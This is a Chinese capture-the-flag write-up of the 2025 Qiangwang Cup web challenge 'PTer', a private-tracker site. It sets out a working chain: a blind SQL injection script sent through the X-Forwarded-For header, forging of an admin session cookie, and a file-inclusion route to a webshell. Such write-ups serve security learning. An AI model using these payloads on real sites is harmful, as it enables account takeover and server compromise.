---
赛事: 强网杯（第九届）
年份: 2025
阶段: 初赛
题目: PTer
方向: Web
来源: https://cn-sec.com/archives/4597169.html, https://www.cnblogs.com/LAMENTXU/articles/19156437
抓取时间: 2026-12-13
完整度: 完整
---

# PTer / Web

## 题面
> 小明最近新购置了一台NAS，在朋友的邀请下成功加入了PT（Private Tracker）站，这个站点最近刚进行了安全更新，但似乎仍然存在问题...
> 请使用小明的账号(qwb:changeme)登录站点。

## 分析

### 1. 入口：`announce.php` 的 SQL 注入
```php
foreach (array("passkey","info_hash","peer_id","event") as $x) {
    if (isset($_GET[$x])) $GLOBALS[$x] = $_GET[$x];      // 不转义，直接进全局
}
foreach (array("port","downloaded","uploaded","left","compact","no_peer_id") as $x) {
    $GLOBALS[$x] = intval($_GET[$x] ?? 0);                // 这些走了 intval
}
foreach (array("info_hash","peer_id","port","downloaded","uploaded","left") as $x)
    if (!isset($GLOBALS[$x])) warn("Missing key: $x");
foreach (array("info_hash","peer_id") as $x)
    if (strlen($GLOBALS[$x]) != 20) warn("Invalid $x ...");
if (isset($passkey) && strlen($passkey) != 32) warn("Invalid passkey ...");
```

前置条件：`info_hash` 必须是平台上已存在的种子 hash（详情页可看到）、`passkey` 是用户控制面板里的密钥（32 字符）。

漏洞在 416 行附近：
```php
$sameIPRecord = mysql_fetch_assoc(sql_query(
    "select id from peers where torrent = $torrentid and userid = $userid and ip = '$ip' limit 1"));
```
`$ip` 来自 `getip()`：
```php
function getip($real = true) {
    if (isset($_SERVER)) {
        if (isset($_SERVER['HTTP_X_FORWARDED_FOR']) && validip($_SERVER['HTTP_X_FORWARDED_FOR'])) {
            $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
        } elseif (isset($_SERVER['HTTP_CLIENT_IP']) && validip($_SERVER['HTTP_CLIENT_IP'])) {
            $ip = $_SERVER['HTTP_CLIENT_IP'];
        } else { $ip = $_SERVER['REMOTE_ADDR'] ?? ''; }
    }
    $ip = trim(trim($ip), ",");
    if ($real && str_contains($ip, ",")) return strstr($ip, ",", true);
    return $ip;
}
```
→ `X-Forwarded-For` 完全可控。另外有
```php
if (!str_contains($trackerUrl, $currentUrl)) warn("you should announce to: $trackerUrl");
```
需要把 `Host` 改成 `pter.qwb.local`。

### 2. 布尔盲注拿 admin 的 `auth_key`
用 `exp(710-(...))` 制造数值溢出错误做布尔条件：

```python
import time, requests

passkey = "0ef547977bb67b8fdf34dbba8ac28efa"
url = "http://xxx/"
sess = requests.Session()
sess.cookies.set("c_secure_pass", "<session cookie>")

def announce(data):
    time.sleep(5)                       # 节流
    payload = f"' or exp(710-( {data} )) and '"
    r = sess.post(url + "announce.php", params={
        "info_hash": bytes.fromhex("2cefbfbd6a5f5227efbfbdefbfbd6befbfbd4aef"),
        "peer_id":   bytes.fromhex("2cefbfbd6a5f5227efbfbdefbfbd6befbfbd4aef"),
        "port": "80", "downloaded": "1", "uploaded": "1", "left": "1",
        "passkey": passkey, "event": "stopped",
    }, headers={"User-Agent": "uTorrent/3000",
                "X-FORWARDED-FOR": payload,
                "Host": "pter.qwb.local"})
    return r.status_code == 200

ans = ""
for i in range(33):
    for c in "1234567890abcdef-":
        q = (f"select length(auth_key) from users "
             f"where auth_key like '{ans}{c}%' and id=1 union select 0 limit 1")
        if announce(q):
            ans += c; print(ans); break
```

（`exp(710 - x)` 在 MySQL 里 x ≥ 710 时溢出报错，用错误 vs 正常的差异做布尔。）

### 3. 伪造登录 cookie
`app/Auth/NexusWebUserProvider.php::validateCredentials`：
```php
list($tokenJson, $signature) = explode('.', base64_decode($credentials["c_secure_pass"]));
$expectedSignature = hash_hmac('sha256', $tokenJson, $user->auth_key);
return hash_equals($expectedSignature, $signature);
```
所以拿到 admin 的 `auth_key` 就能自签：
```php
<?php
$data = json_encode(array("user_id" => "1", "expires" => 1992307586));
$s = hash_hmac('sha256', $data, "<admin_auth_key>");
echo base64_encode($data . "." . $s);
```
把结果塞进 `c_secure_pass` cookie 即成为 admin。

### 4. 后台拿 shell
1. 后台「站点设置」里可以**允许上传 php**，但 `public/` 目录的写权限被去掉了；
2. 改走文件包含点 `public/page.php`：
```php
<?php
require "../include/bittorrent.php";
if (!empty($_REQUEST['view'])) {
    $view = trim($_REQUEST['view'], "/.");
    $view = str_replace(".", "/", $view);
    if (!empty($_REQUEST['plugin'])) { ... }
    else { $viewFile = ROOT_PATH . "resources/views/$view"; }
    if (!str_ends_with($viewFile, ".php")) $viewFile .= ".php";
    if (file_exists($viewFile)) { require $viewFile; }
    ...
}
```
3. 想办法把「种子附件目录」改到 `resources/views/` 下（后台有附件路径设置），然后通过任意编辑框（如站点公告、论坛签名）上传一个 php；
4. 上传文件名格式是 `[日期(秒)][文件md5].php`，知道上传时刻和内容即可算出 md5 → 拼出文件名 → 访问 `page.php?view=<算出的文件名>` 包含执行。

## 脚本
`sqli_blind.py`（盲注拿 auth_key）、`forge_cookie.php`（自签 cookie）、`include.php`（page.php 包含 payload）。

## flag
公开题解未给出 flag 明文（SAINTSEC 与 LAMENTXU 都到「后台 shell」为止）。

## 备注
- 该题的关键不是 SQLi 本身，而是 **`exp()` 溢出做布尔** + **`c_secure_pass` 的 HMAC 结构** + **`page.php` 的文件包含** 三连。
- `resources/views/$view` 里 `str_replace(".", "/", $view)` 是这道题第二个可利用点（把 `.` 变成目录分隔符）。
